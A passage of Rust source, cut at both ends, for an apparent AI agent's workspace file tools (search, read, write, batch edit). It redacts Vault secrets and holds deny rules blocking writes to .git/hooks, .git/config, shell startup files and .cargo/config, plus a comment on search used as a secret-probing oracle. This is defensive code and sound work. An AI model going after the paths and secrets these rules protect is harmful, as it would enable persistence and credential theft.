                start_depth,
                skip_noisy,
                fail_on_perm_denied,
                &secret_paths_owned,
                glob_owned.as_ref(),
                &mut visited_entries,
                &mut file_rels,
                &mut scan_limit_hit,
            )?;

            let mut matches = Vec::new();
            let mut unreadable_under_group = Vec::new();
            let mut truncated = scan_limit_hit;

            for file_rel in file_rels {
                if matches.len() >= max_results {
                    truncated = true;
                    break;
                }
                let fs_path = file_rel.resolve_under(&agent_root_owned);
                match open_workspace_regular_file(&fs_path) {
                    Ok((file, fmeta)) => {
                        if fmeta.len() > WORKSPACE_TEXT_MAX_BYTES as u64 {
                            continue;
                        }
                        let mut buf = Vec::new();
                        if file
                            .take((WORKSPACE_TEXT_MAX_BYTES + 1) as u64)
                            .read_to_end(&mut buf)
                            .is_ok()
                            && buf.len() <= WORKSPACE_TEXT_MAX_BYTES
                        {
                            search_in_file_bytes(
                                file_rel.as_str(),
                                &buf,
                                &matcher_owned,
                                max_results,
                                &redactor_owned,
                                &mut matches,
                                &mut truncated,
                            );
                        }
                    }
                    Err(WorkspaceOpError::Io(_))
                        if matches!(ws_identity, SandboxIdentity::SwitchTo { .. }) =>
                    {
                        unreadable_under_group.push(file_rel);
                    }
                    Err(_) => {}
                }
            }

            Ok((matches, unreadable_under_group, truncated))
        },
        )
        .await
    };

    let (mut matches, fallback_rels, mut truncated) = match candidate_res {
        Ok(Ok(tuple)) => tuple,
        #[cfg(unix)]
        Ok(Err(WalkAttemptError::PermissionDenied)) => {
            if let SandboxIdentity::SwitchTo { uid, .. } = config.identity() {
                match collect_searchable_files_via_sandbox(
                    agent_root,
                    &rel,
                    skip_noisy,
                    secret_paths,
                    glob_filter.as_ref(),
                    Some(uid),
                )
                .await
                {
                    Ok((rels, scan_cap_hit)) => (Vec::new(), rels, scan_cap_hit),
                    Err(err) => return workspace_op_err_to_tool_result(err),
                }
            } else {
                return workspace_op_err_to_tool_result(WorkspaceOpError::Io(
                    "permission denied".to_string(),
                ));
            }
        }
        #[cfg(not(unix))]
        Ok(Err(WalkAttemptError::PermissionDenied)) => {
            return workspace_op_err_to_tool_result(WorkspaceOpError::Io(
                "permission denied".to_string(),
            ));
        }
        Ok(Err(WalkAttemptError::Op(err))) => return workspace_op_err_to_tool_result(err),
        Err(join_err) => return tool_err("workspace_io", join_err.to_string()),
    };

    // Fallback for `0600` files or `0700` directories in `SwitchTo` container mode.
    for file_rel in fallback_rels {
        if matches.len() >= max_results {
            truncated = true;
            break;
        }
        if let Ok(read_res) = read_workspace_file_bounded(
            config.identity(),
            agent_root.to_path_buf(),
            file_rel.clone(),
            WORKSPACE_TEXT_MAX_BYTES,
            true,
        )
        .await
        {
            search_in_file_bytes(
                file_rel.as_str(),
                &read_res.bytes,
                &matcher,
                max_results,
                redactor,
                &mut matches,
                &mut truncated,
            );
        }
    }

    (
        true,
        json!({
            "ok": true,
            "query": query,
            "path": rel.as_str(),
            "matches": matches,
            "truncated": truncated,
        }),
    )
}

#[allow(clippy::too_many_arguments)]
fn collect_searchable_files_recursive(
    dir_fs: &Path,
    dir_rel: &str,
    depth: usize,
    start_depth: usize,
    skip_noisy: bool,
    fail_on_perm_denied: bool,
    secret_paths: &BTreeSet<String>,
    glob_filter: Option<&CompiledGlob>,
    visited_entries: &mut usize,
    out: &mut Vec<WorkspaceRelPath>,
    scan_limit_hit: &mut bool,
) -> Result<(), WalkAttemptError> {
    if depth >= WORKSPACE_MAX_DEPTH {
        return Ok(());
    }
    let read_dir = match fs::read_dir(dir_fs) {
        Ok(rd) => rd,
        Err(err) if err.kind() == std::io::ErrorKind::PermissionDenied => {
            if fail_on_perm_denied || depth == start_depth {
                return Err(WalkAttemptError::PermissionDenied);
            }
            return Ok(());
        }
        Err(err) if depth == start_depth => {
            return Err(WalkAttemptError::Op(WorkspaceOpError::Io(err.to_string())));
        }
        Err(_) => return Ok(()),
    };
    let mut entries: Vec<(bool, String, PathBuf)> = Vec::new();
    for item in read_dir.flatten() {
        let fname = item.file_name();
        let Some(name) = fname.to_str() else {
            continue;
        };
        if name.is_empty()
            || name == "."
            || name == ".."
            || is_internal_temp_name(name)
            || name
                .chars()
                .any(|c| c == '/' || c == '\\' || c.is_control())
        {
            continue;
        }
        let fs_path = item.path();
        let Ok(meta) = fs::symlink_metadata(&fs_path) else {
            continue;
        };
        let ft = meta.file_type();
        if ft.is_symlink() {
            continue;
        }
        if ft.is_dir() {
            if is_ignored_recursive_dir(name, skip_noisy) {
                continue;
            }
            entries.push((true, name.to_string(), fs_path));
        } else if ft.is_file() && meta.len() <= WORKSPACE_TEXT_MAX_BYTES as u64 {
            entries.push((false, name.to_string(), fs_path));
        }
    }
    entries.sort_by(|a, b| {
        a.1.to_ascii_lowercase()
            .cmp(&b.1.to_ascii_lowercase())
            .then_with(|| a.1.cmp(&b.1))
    });

    for (is_dir, name, fs_path) in entries {
        *visited_entries += 1;
        if *visited_entries > SEARCH_MAX_VISITED_ENTRIES {
            *scan_limit_hit = true;
            return Ok(());
        }
        let child_rel_str = if dir_rel.is_empty() {
            name
        } else {
            format!("{dir_rel}/{name}")
        };
        if is_dir {
            collect_searchable_files_recursive(
                &fs_path,
                &child_rel_str,
                depth + 1,
                start_depth,
                skip_noisy,
                fail_on_perm_denied,
                secret_paths,
                glob_filter,
                visited_entries,
                out,
                scan_limit_hit,
            )?;
            if *scan_limit_hit {
                return Ok(());
            }
        } else {
            if secret_paths.contains(&child_rel_str) {
                continue;
            }
            if let Some(gf) = glob_filter
                && !gf.is_match(&child_rel_str)
            {
                continue;
            }
            if out.len() >= SEARCH_MAX_SCANNED_FILES {
                *scan_limit_hit = true;
                return Ok(());
            }
            if let Ok(parsed) = WorkspaceRelPath::parse(&child_rel_str) {
                out.push(parsed);
            }
        }
    }
    Ok(())
}

fn search_in_file_bytes(
    rel_path: &str,
    bytes: &[u8],
    matcher: &SearchMatcher,
    max_results: usize,
    redactor: &VaultRedactor,
    matches: &mut Vec<ToolSearchMatch>,
    truncated: &mut bool,
) {
    let Ok(decoded) = DecodedTextFile::decode(bytes) else {
        return;
    };
    // Scrub before matching so a query or regex can never probe raw Vault secret values via search oracle!
    let scrubbed_doc = if redactor.is_empty() {
        decoded.normalized_text
    } else {
        redactor.redact_text(&decoded.normalized_text)
    };

    for (idx, line) in split_logical_lines(&scrubbed_doc).into_iter().enumerate() {
        if matcher.is_match(line) {
            if matches.len() >= max_results {
                *truncated = true;
                return;
            }
            matches.push(ToolSearchMatch {
                path: rel_path.to_string(),
                line: idx + 1,
                text: truncate_line_preview(line, SEARCH_MATCH_LINE_MAX_BYTES),
            });
        }
    }
}

fn truncate_line_preview(line: &str, max_bytes: usize) -> String {
    if line.len() <= max_bytes {
        return line.to_string();
    }
    let mut end = max_bytes;
    while end > 0 && !line.is_char_boundary(end) {
        end -= 1;
    }
    format!("{}…", &line[..end])
}

async fn exec_read_file(
    config: &ShellExecConfig,
    workdir: &AgentWorkdir,
    agent_root: &Path,
    arguments: &Value,
    secret_paths: &BTreeSet<String>,
    redactor: &VaultRedactor,
) -> (bool, Value) {
    let Some(raw_path) = arguments.get("path").and_then(Value::as_str) else {
        return tool_err("invalid_arguments", "missing required string 'path'");
    };
    let rel = match normalize_agent_workspace_path(
        raw_path,
        config.workspace_root(),
        workdir.as_str(),
        false,
    ) {
        Ok(r) => r,
        Err(err) => return workspace_op_err_to_tool_result(err),
    };
    if secret_paths.contains(rel.as_str()) {
        return tool_err(
            "secret_file_protected",
            "reading Vault materialized secret files is forbidden",
        );
    }

    let start_line = match parse_optional_usize_zero_as_none(arguments, "start_line") {
        Ok(v) => v,
        Err(msg) => return tool_err("invalid_arguments", msg),
    };
    let end_line = match parse_optional_usize_zero_as_none(arguments, "end_line") {
        Ok(v) => v,
        Err(msg) => return tool_err("invalid_arguments", msg),
    };

    let read_res = match read_workspace_file_bounded(
        config.identity(),
        agent_root.to_path_buf(),
        rel.clone(),
        WORKSPACE_TEXT_MAX_BYTES,
        true,
    )
    .await
    {
        Ok(r) => r,
        Err(err) => return workspace_op_err_to_tool_result(err),
    };

    let decoded = match DecodedTextFile::decode(&read_res.bytes) {
        Ok(d) => d,
        Err(err) => return text_decode_err_to_tool_result(err),
    };
    let scrubbed_text = if redactor.is_empty() {
        decoded.normalized_text
    } else {
        redactor.redact_text(&decoded.normalized_text)
    };

    let slice = match read_numbered_slice(&scrubbed_text, start_line, end_line) {
        Ok(s) => s,
        Err(msg) => return tool_err("invalid_arguments", msg),
    };

    (
        true,
        json!({
            "ok": true,
            "path": rel.as_str(),
            "rev": decoded.rev,
            "total_lines": slice.total_lines,
            "start_line": slice.start_line,
            "end_line": slice.end_line,
            "truncated": slice.truncated,
            "line_ending": decoded.line_ending.as_str(),
            "content": slice.content,
        }),
    )
}

fn parse_optional_positive_usize(arguments: &Value, key: &str) -> Result<Option<usize>, String> {
    let Some(val) = arguments.get(key) else {
        return Ok(None);
    };
    if val.is_null() {
        return Ok(None);
    }
    let Some(raw) = val.as_u64() else {
        return Err(format!("{key} must be a positive integer"));
    };
    if raw == 0 {
        return Err(format!("{key} must be >= 1"));
    }
    usize::try_from(raw)
        .map(Some)
        .map_err(|_| format!("{key} is out of range"))
}

/// Parse an optional integer parameter where `null` or `0` means "unset / use default",
/// accommodating strict structured-output decoders that emit `0` for omitted integer fields.
fn parse_optional_usize_zero_as_none(
    arguments: &Value,
    key: &str,
) -> Result<Option<usize>, String> {
    let Some(val) = arguments.get(key) else {
        return Ok(None);
    };
    if val.is_null() {
        return Ok(None);
    }
    let Some(raw) = val.as_u64() else {
        return Err(format!("{key} must be a non-negative integer"));
    };
    if raw == 0 {
        return Ok(None);
    }
    usize::try_from(raw)
        .map(Some)
        .map_err(|_| format!("{key} is out of range"))
}

/// Returns `true` when `val` carries a non-default single-file argument (`null`, `""`, `[]`, and
/// `false` are treated as empty structured-output defaults when disambiguating mutually exclusive modes).
fn is_populated_single_file_arg(key: &str, val: &Value) -> bool {
    match val {
        Value::Null => false,
        Value::String(s) => {
            if matches!(key, "path" | "expected_rev") {
                !s.trim().is_empty()
            } else {
                !s.is_empty()
            }
        }
        Value::Array(arr) => !arr.is_empty(),
        Value::Bool(b) => *b,
        _ => true,
    }
}

fn has_populated_edit_fields(item: &Value) -> bool {
    ["old_text", "new_text", "replace_all", "edits"]
        .iter()
        .any(|&k| {
            item.get(k)
                .is_some_and(|v| is_populated_single_file_arg(k, v))
        })
}

async fn exec_write_file(
    config: &ShellExecConfig,
    workdir: &AgentWorkdir,
    agent_root: &Path,
    arguments: &Value,
    vault_secrets: &[ResolvedVaultSecret],
    secret_paths: &BTreeSet<String>,
    mutations: &mut Vec<CapturedWorkspaceMutation>,
) -> (bool, Value) {
    let Some(raw_path) = arguments.get("path").and_then(Value::as_str) else {
        return tool_err("invalid_arguments", "missing required string 'path'");
    };
    let Some(content) = arguments.get("content").and_then(Value::as_str) else {
        return tool_err("invalid_arguments", "missing required string 'content'");
    };
    if content.len() > WORKSPACE_TEXT_MAX_BYTES {
        return tool_err(
            "file_too_large",
            format!("content exceeds the {WORKSPACE_TEXT_MAX_BYTES} byte limit"),
        );
    }
    if content.as_bytes().contains(&0) {
        return tool_err(
            "binary_file_not_supported",
            "content cannot contain NUL bytes",
        );
    }

    let rel = match normalize_agent_workspace_path(
        raw_path,
        config.workspace_root(),
        workdir.as_str(),
        false,
    ) {
        Ok(r) => r,
        Err(err) => return workspace_op_err_to_tool_result(err),
    };
    if secret_paths.contains(rel.as_str()) {
        return tool_err(
            "secret_file_protected",
            "modifying Vault materialized secret files is forbidden",
        );
    }
    if is_protected_git_path(rel.as_str()) {
        return tool_err(
            "protected_git_path",
            "writing to .git/hooks or .git/config is forbidden",
        );
    }
    if is_protected_shell_startup_path(rel.as_str()) {
        return tool_err(
            "protected_shell_startup_path",
            "writing to shell or debugger startup files (.bashrc, .profile, .zshrc, .inputrc) is forbidden",
        );
    }
    if is_protected_cargo_config_path(rel.as_str()) {
        return tool_err(
            "protected_cargo_config_path",
            "writing to .cargo/config or .cargo/config.toml is forbidden",
        );
    }

    let overwrite = arguments
        .get("overwrite")
        .and_then(Value::as_bool)
        .unwrap_or(false);
    let expected_rev = arguments
        .get("expected_rev")
        .and_then(Value::as_str)
        .map(str::trim)
        .filter(|s| !s.is_empty());

    if let Err(skill_err) = validate_workspace_skill_write(rel.as_str(), content) {
        return tool_err("invalid_skill_markdown", skill_err);
    }

    // Inspect existing file (if any) under the agent's read identity.
    let existing = match read_workspace_file_bounded(
        config.identity(),
        agent_root.to_path_buf(),
        rel.clone(),
        WORKSPACE_TEXT_MAX_BYTES,
        false,
    )
    .await
    {
        Ok(existing_read) => Some(existing_read),
        Err(WorkspaceOpError::NotFound(_)) => None,
        Err(err) => return workspace_op_err_to_tool_result(err),
    };

    if let Some(ref ex) = existing {
        let current_rev = compute_file_rev(&ex.bytes);
        if !overwrite {
            let line_count = std::str::from_utf8(&ex.bytes)
                .ok()
                .map(|s| split_logical_lines(&normalize_newlines(s)).len());
            return (
                false,
                json!({
                    "error": "already_exists",
                    "path": rel.as_str(),
                    "rev": current_rev,
                    "size": ex.total_size,
                    "total_lines": line_count,
                    "detail": "file already exists; use `edit_file` for surgical edits or pass `overwrite: true` to replace the entire file",
                }),
            );
        }
        if let Some(exp) = expected_rev
            && exp != current_rev
        {
            return (
                false,
                json!({
                    "error": "conflict_rev_mismatch",
                    "path": rel.as_str(),
                    "expected_rev": exp,
                    "actual_rev": current_rev,
                    "detail": "file changed on disk since expected_rev; call `read_file` to inspect the latest content",
                }),
            );
        }
    } else if let Some(exp) = expected_rev {
        return (
            false,
            json!({
                "error": "conflict_rev_mismatch",
                "path": rel.as_str(),
                "expected_rev": exp,
                "actual_rev": Value::Null,
                "detail": "expected_rev was provided, but the file does not exist yet",
            }),
        );
    }

    let existing_str = existing
        .as_ref()
        .and_then(|ex| std::str::from_utf8(&ex.bytes).ok());
    let secret_names: Vec<&str> = vault_secrets.iter().map(|s| s.name.as_str()).collect();
    if let Some(marker) = find_introduced_redacted_placeholder(existing_str, content, &secret_names)
    {
        return tool_err(
            "redacted_placeholder_forbidden",
            format!(
                "refusing to write literal placeholder '{marker}' to disk (would overwrite a real Vault secret)"
            ),
        );
    }

    // Preserve existing BOM/CRLF when overwriting a valid text file unless caller wrote explicit CRLF.
    let bytes_to_write = if let Some(ref ex) = existing
        && ex.total_size <= WORKSPACE_TEXT_MAX_BYTES as u64
        && let Ok(decoded_existing) = DecodedTextFile::decode(&ex.bytes)
    {
        decoded_existing.encode_overwrite(content)
    } else {
        content.as_bytes().to_vec()
    };

    if let Err(err) = write_workspace_file_atomic(
        config.workspace_identity(),
        agent_root.to_path_buf(),
        rel.clone(),
        bytes_to_write.clone(),
        overwrite,
    )
    .await
    {
        return workspace_op_err_to_tool_result(err);
    }

    let new_rev = compute_file_rev(&bytes_to_write);
    mutations.push(CapturedWorkspaceMutation {
        path: rel.as_str().to_string(),
        existed_before: existing.is_some(),
        before_oversized: existing
            .as_ref()
            .is_some_and(|ex| ex.total_size > WORKSPACE_JOURNAL_SNAPSHOT_MAX_BYTES as u64),
        before_bytes: existing.as_ref().map(|ex| ex.bytes.clone()),
        after_bytes: bytes_to_write.clone(),
        after_rev: new_rev.clone(),
    });
    let total_lines = split_logical_lines(&normalize_newlines(content)).len();
    let mut response = json!({
        "ok": true,
        "path": rel.as_str(),
        "rev": new_rev,
        "bytes_written": bytes_to_write.len(),
        "total_lines": total_lines,
        "overwritten": existing.is_some(),
        "mutated": true,
    });
    attach_post_edit_lsp_diagnostics(
        &mut response,
        config,
        workdir.as_str(),
        agent_root,
        &rel,
        content,
    )
    .await;
    (true, response)
}

#[allow(clippy::too_many_arguments)]
async fn exec_edit_file(
    config: &ShellExecConfig,
    workdir: &AgentWorkdir,
    agent_root: &Path,
    arguments: &Value,
    vault_secrets: &[ResolvedVaultSecret],
    secret_paths: &BTreeSet<String>,
    redactor: &VaultRedactor,
    mutations: &mut Vec<CapturedWorkspaceMutation>,
) -> (bool, Value) {
    let has_single_level_fields = [
        "path",
        "old_text",
        "new_text",
        "replace_all",
        "edits",
        "expected_rev",
    ]
    .iter()
    .any(|&k| {
        arguments
            .get(k)
            .is_some_and(|v| is_populated_single_file_arg(k, v))
    });

    if let Some(files_val) = arguments.get("files").filter(|v| !v.is_null()) {
        let Some(files_arr) = files_val.as_array() else {
            return tool_err("invalid_arguments", "`files` must be a non-empty array");
        };
        if !files_arr.is_empty() {
            if has_single_level_fields {
                return tool_err(
                    "invalid_arguments",
                    "cannot combine `files` batch mode with top-level single-file arguments (`path`, `old_text`, `new_text`, `replace_all`, `edits`, `expected_rev`)",
                );
            }
            return exec_edit_file_batch(
                config,
                workdir,
                agent_root,
                arguments,
                vault_secrets,
                secret_paths,
                redactor,
                mutations,
            )
            .await;
        }
        if !has_single_level_fields {
            return tool_err("invalid_arguments", "`files` array cannot be empty");
        }
    }

    let Some(raw_path) = arguments.get("path").and_then(Value::as_str) else {
        return tool_err("invalid_arguments", "missing required string 'path'");
    };
    let rel = match normalize_agent_workspace_path(
        raw_path,
        config.workspace_root(),
        workdir.as_str(),
        false,
    ) {
        Ok(r) => r,
        Err(err) => return workspace_op_err_to_tool_result(err),
    };
    if secret_paths.contains(rel.as_str()) {
        return tool_err(
            "secret_file_protected",
            "editing Vault materialized secret files is forbidden",
        );
    }
    if is_protected_git_path(rel.as_str()) {
        return tool_err(
            "protected_git_path",
            "editing .git/hooks or .git/config is forbidden",
        );
    }
    if is_protected_shell_startup_path(rel.as_str()) {
        return tool_err(
            "protected_shell_startup_path",
            "editing shell or debugger startup files (.bashrc, .profile, .zshrc, .inputrc) is forbidden",
        );
    }
    if is_protected_cargo_config_path(rel.as_str()) {
        return tool_err(
            "protected_cargo_config_path",
            "editing .cargo/config or .cargo/config.toml is forbidden",
        );
    }

    let operations = match parse_edit_operations(arguments) {
        Ok(ops) => ops,
        Err(msg) => return tool_err("invalid_arguments", msg),
    };
    let expected_rev = arguments
        .get("expected_rev")
        .and_then(Value::as_str)
        .map(str::trim)
        .filter(|s| !s.is_empty());

    let read_res = match read_workspace_file_bounded(
        config.identity(),
        agent_root.to_path_buf(),
        rel.clone(),
        WORKSPACE_TEXT_MAX_BYTES,
        true,
    )
    .await
    {
        Ok(r) => r,
        Err(err) => return workspace_op_err_to_tool_result(err),
    };

    let decoded = match DecodedTextFile::decode(&read_res.bytes) {
        Ok(d) => d,
        Err(err) => return text_decode_err_to_tool_result(err),
    };

    if let Some(exp) = expected_rev
        && exp != decoded.rev
    {
        return (
            false,
            json!({
                "error": "conflict_rev_mismatch",
                "path": rel.as_str(),
                "expected_rev": exp,
                "actual_rev": decoded.rev,
                "detail": "file changed on disk since expected_rev; call `read_file` to inspect the latest content",
            }),
        );
    }

    let secret_names: Vec<&str> = vault_secrets.iter().map(|s| s.name.as_str()).collect();
    if !secret_names.is_empty() {
        for (idx, op) in operations.iter().enumerate() {
            let edit_index = idx + 1;
            let norm_old = normalize_newlines(&op.old_text);
            if let Some(marker) = find_introduced_redacted_placeholder(
                Some(&decoded.normalized_text),
                &norm_old,
                &secret_names,
            ) {
                return (
                    false,
                    json!({
                        "error": "redacted_placeholder_forbidden",
                        "path": rel.as_str(),
                        "rev": decoded.rev,
                        "edit_index": edit_index,
                        "placeholder": marker,
                        "detail": format!(
                            "edit #{edit_index} `old_text` contains Vault redaction marker '{marker}', which is scrubbed in `read_file` output and is not literally present on disk; narrow `old_text`/`new_text` to exclude redacted lines (or split edits above and below the secret line into `edits[]`)"
                        ),
                    }),
                );
            }
            let norm_new = normalize_newlines(&op.new_text);
            if let Some(marker) = find_introduced_redacted_placeholder(
                Some(&decoded.normalized_text),
                &norm_new,
                &secret_names,
            ) {
                return (
                    false,
                    json!({
                        "error": "redacted_placeholder_forbidden",
                        "path": rel.as_str(),
                        "rev": decoded.rev,
                        "edit_index": edit_index,
                        "placeholder": marker,
                        "detail": format!(
                            "edit #{edit_index} `new_text` contains Vault redaction marker '{marker}'; refusing to write literal placeholder to disk (exclude redacted lines from your edit or inject secrets via environment/Vault)"
                        ),
                    }),
                );
            }
        }
    }

    let outcome = match apply_edits(&decoded.normalized_text, &operations) {
        Ok(out) => out,
        Err(err) => {
            return edit_apply_err_to_tool_result(rel.as_str(), &decoded.rev, err, redactor);
        }
    };

    if let Some(marker) = find_introduced_redacted_placeholder(
        Some(&decoded.normalized_text),
        &outcome.updated_text,
        &secret_names,
    ) {
        return tool_err(
            "redacted_placeholder_forbidden",
            format!(
                "refusing to write literal placeholder '{marker}' to disk (would overwrite a real Vault secret)"
            ),
        );
    }

    if let Err(skill_err) = validate_workspace_skill_write(rel.as_str(), &outcome.updated_text) {
        return tool_err("invalid_skill_markdown", skill_err);
    }

    let encoded_bytes = decoded.encode(&outcome.updated_text);
    if encoded_bytes.len() > WORKSPACE_TEXT_MAX_BYTES {
        return tool_err(
            "file_too_large",
            format!("edited file exceeds the {WORKSPACE_TEXT_MAX_BYTES} byte limit"),
        );
    }

    if let Err(err) = write_workspace_file_atomic(
        config.workspace_identity(),
        agent_root.to_path_buf(),
        rel.clone(),
        encoded_bytes.clone(),
        true,
    )
    .await
    {
        return workspace_op_err_to_tool_result(err);
    }

    let new_rev = compute_file_rev(&encoded_bytes);
    mutations.push(CapturedWorkspaceMutation {
        path: rel.as_str().to_string(),
        existed_before: true,
        before_oversized: read_res.total_size > WORKSPACE_JOURNAL_SNAPSHOT_MAX_BYTES as u64,
        before_bytes: Some(read_res.bytes),
        after_bytes: encoded_bytes,
        after_rev: new_rev.clone(),
    });
    let scrubbed_snippet = if redactor.is_empty() {
        outcome.snippet
    } else {
        redactor.redact_text(&outcome.snippet)
    };

    let mut response = json!({
        "ok": true,
        "path": rel.as_str(),
        "rev": new_rev,
        "edits_applied": outcome.edits_applied,
        "match_tiers": outcome.match_tiers,
        "mutated": true,
        "snippet": scrubbed_snippet,
    });
    attach_post_edit_lsp_diagnostics(
        &mut response,
        config,
        workdir.as_str(),
        agent_root,
        &rel,
        &outcome.updated_text,
    )
    .await;
    (true, response)
}

fn parse_edit_operations(arguments: &Value) -> Result<Vec<EditOperation>, String> {
    let has_populated_single = ["old_text", "new_text", "replace_all"].iter().any(|&k| {
        arguments
            .get(k)
            .is_some_and(|v| is_populated_single_file_arg(k, v))
    });

    if let Some(batch_val) = arguments.get("edits").filter(|v| !v.is_null()) {
        let Some(arr) = batch_val.as_array() else {
            return Err("`edits` must be an array of { old_text, new_text } objects".to_string());
        };
        if !arr.is_empty() {
            if has_populated_single {
                return Err(
                    "provide either `old_text` + `new_text` OR `edits`, not both at once"
                        .to_string(),
                );
            }
            if arr.len() > EDIT_FILE_MAX_EDITS {
                return Err(format!(
                    "`edits` array exceeds the maximum of {EDIT_FILE_MAX_EDITS} operations"
                ));
            }
            let mut ops = Vec::with_capacity(arr.len());
            for (i, item) in arr.iter().enumerate() {
                let idx = i + 1;
                let Some(old_text) = item.get("old_text").and_then(Value::as_str) else {
                    return Err(format!("edits[{idx}]: missing string `old_text`"));
                };
                let Some(new_text) = item.get("new_text").and_then(Value::as_str) else {
                    return Err(format!("edits[{idx}]: missing string `new_text`"));
                };
                let replace_all = item
                    .get("replace_all")
                    .and_then(Value::as_bool)
                    .unwrap_or(false);
                ops.push(EditOperation {
                    old_text: old_text.to_string(),
                    new_text: new_text.to_string(),
                    replace_all,
                });
            }
            return Ok(ops);
        }
        if !has_populated_single {
            return Err("`edits` array cannot be empty".to_string());
        }
    }

    let Some(old_text) = arguments.get("old_text").and_then(Value::as_str) else {
        return Err("provide `old_text` and `new_text` (or a non-empty `edits` array)".to_string());
    };
    let Some(new_text) = arguments.get("new_text").and_then(Value::as_str) else {
        return Err("missing required string `new_text`".to_string());
    };
    let replace_all = arguments
        .get("replace_all")
        .and_then(Value::as_bool)
        .unwrap_or(false);

    Ok(vec![EditOperation {
        old_text: old_text.to_string(),
        new_text: new_text.to_string(),
        replace_all,
    }])
}

fn edit_apply_err_to_tool_result(
    rel_path: &str,
    rev: &str,
    err: EditApplyError,
    redactor: &VaultRedactor,
) -> (bool, Value) {
    let detail = err.to_string();
    match err {
        EditApplyError::EmptyBatch | EditApplyError::TooManyEdits => {
            tool_err("invalid_arguments", detail)
        }
        EditApplyError::EmptyOldText { edit_index } => (
            false,
            json!({
                "error": "empty_old_text",
                "path": rel_path,
                "rev": rev,
                "edit_index": edit_index,
                "detail": detail,
            }),
        ),
        EditApplyError::IdenticalTexts { edit_index } => (
            false,
            json!({
                "error": "identical_texts",
                "path": rel_path,
                "rev": rev,
                "edit_index": edit_index,
                "detail": detail,
            }),
        ),
        EditApplyError::AmbiguousMatch {
            edit_index,
            count,
            match_lines,
            ..
        } => (
            false,
            json!({
                "error": "ambiguous_match",
                "path": rel_path,
                "rev": rev,
                "edit_index": edit_index,
                "match_count": count,
                "match_lines": match_lines,
                "detail": detail,
            }),
        ),
        EditApplyError::NotFound {
            edit_index,
            closest_match,
        } => {
            let scrubbed_closest = closest_match.map(
                |ClosestMatchHint {
                     start_line,
                     end_line,
                     snippet,
                 }| {
                    let clean = if redactor.is_empty() {
                        snippet
                    } else {
                        redactor.redact_text(&snippet)
                    };
                    json!({
                        "start_line": start_line,
                        "end_line": end_line,
                        "snippet": clean,
                    })
                },
            );
            (
                false,
                json!({
                    "error": "old_text_not_found",
                    "path": rel_path,
                    "rev": rev,
                    "edit_index": edit_index,
                    "detail": detail,
                    "closest_match": scrubbed_closest,
                }),
            )
        }
    }
}

enum BatchFileResultKind {
    Write {
        bytes_written: usize,
        total_lines: usize,
        overwritten: bool,
    },
    Edit {
        edits_applied: usize,
        match_tiers: Vec<MatchTier>,
    },
}

struct StagedBatchFile {
    rel: WorkspaceRelPath,
    updated_text: String,
    encoded_bytes: Vec<u8>,
    overwrite_on_disk: bool,
    original_bytes: Option<Vec<u8>>,
    result_kind: BatchFileResultKind,
}

fn enrich_batch_file_error(
    mut err_val: Value,
    file_index: usize,
    rel_path: Option<&str>,
) -> (bool, Value) {
    if let Some(map) = err_val.as_object_mut() {
        map.insert("file_index".to_string(), json!(file_index));
        if let Some(p) = rel_path
            && !map.contains_key("path")
        {
            map.insert("path".to_string(), json!(p));
        }
    }
    (false, err_val)
}

#[allow(clippy::too_many_arguments)]
async fn exec_edit_file_batch(
    config: &ShellExecConfig,
    workdir: &AgentWorkdir,
    agent_root: &Path,
    arguments: &Value,
    vault_secrets: &[ResolvedVaultSecret],
    secret_paths: &BTreeSet<String>,
    redactor: &VaultRedactor,
    mutations: &mut Vec<CapturedWorkspaceMutation>,
) -> (bool, Value) {
    let Some(files_arr) = arguments.get("files").and_then(Value::as_array) else {
        return tool_err("invalid_arguments", "`files` must be a non-empty array");
    };
    if files_arr.is_empty() {
        return tool_err("invalid_arguments", "`files` array cannot be empty");
    }
    if files_arr.len() > EDIT_FILE_MAX_BATCH_FILES {
        return tool_err(
            "invalid_arguments",
            format!(
                "`files` array exceeds the maximum of {EDIT_FILE_MAX_BATCH_FILES} files per transaction"
            ),
        );
    }

    let secret_names: Vec<&str> = vault_secrets.iter().map(|s| s.name.as_str()).collect();
    let mut seen_paths: std::collections::HashMap<String, usize> =
        std::collections::HashMap::with_capacity(files_arr.len());
    let mut staged: Vec<StagedBatchFile> = Vec::with_capacity(files_arr.len());
    let mut total_staged_bytes: usize = 0;

    // Phase 1: 100% in-memory pre-validation & staging (zero disk mutations if any entry fails).
    for (idx, item) in files_arr.iter().enumerate() {
        let file_index = idx + 1;
        if !item.is_object() {
            return enrich_batch_file_error(
                tool_err(
                    "invalid_arguments",
                    format!("files[{file_index}] must be an object"),
                )
                .1,
                file_index,
                None,
            );
        }
        let Some(raw_path) = item.get("path").and_then(Value::as_str) else {
            return enrich_batch_file_error(
                tool_err(
                    "invalid_arguments",
                    format!("files[{file_index}]: missing required string 'path'"),
                )
                .1,
                file_index,
                None,
            );
        };
        let rel = match normalize_agent_workspace_path(
            raw_path,
            config.workspace_root(),
            workdir.as_str(),
            false,
        ) {
            Ok(r) => r,
            Err(err) => {
                return enrich_batch_file_error(
                    workspace_op_err_to_tool_result(err).1,
                    file_index,
                    None,
                );
            }
        };

        if let Some(&first_file_index) = seen_paths.get(rel.as_str()) {
            return (
                false,
                json!({
                    "error": "duplicate_file_path",
                    "file_index": file_index,
                    "first_file_index": first_file_index,
                    "path": rel.as_str(),
                    "detail": format!(
                        "files[{file_index}] targets '{}', which already appears at files[{first_file_index}]; combine multiple edits to the same file into a single entry's `edits` array",
                        rel.as_str()
                    ),
                }),
            );
        }
        seen_paths.insert(rel.as_str().to_string(), file_index);

        if secret_paths.contains(rel.as_str()) {
            return enrich_batch_file_error(
                tool_err(
                    "secret_file_protected",
                    "modifying Vault materialized secret files is forbidden",
                )
                .1,
                file_index,
                Some(rel.as_str()),
            );
        }
        if is_protected_git_path(rel.as_str()) {
            return enrich_batch_file_error(
                tool_err(
                    "protected_git_path",
                    "modifying .git/hooks or .git/config is forbidden",
                )
                .1,
                file_index,
                Some(rel.as_str()),
            );
        }
        if is_protected_shell_startup_path(rel.as_str()) {
            return enrich_batch_file_error(
                tool_err(
                    "protected_shell_startup_path",
                    "modifying shell or debugger startup files (.bashrc, .profile, .zshrc, .inputrc) is forbidden",
                )
                .1,
                file_index,
                Some(rel.as_str()),
            );
        }
        if is_protected_cargo_config_path(rel.as_str()) {
            return enrich_batch_file_error(
                tool_err(
                    "protected_cargo_config_path",
                    "modifying .cargo/config or .cargo/config.toml is forbidden",
                )
                .1,
                file_index,
                Some(rel.as_str()),
            );
        }

        let raw_content = item.get("content").filter(|v| !v.is_null());
        let content_opt = match raw_content {
            None => None,
            Some(Value::String(s)) => Some(s.as_str()),
            Some(_) => {
                return enrich_batch_file_error(
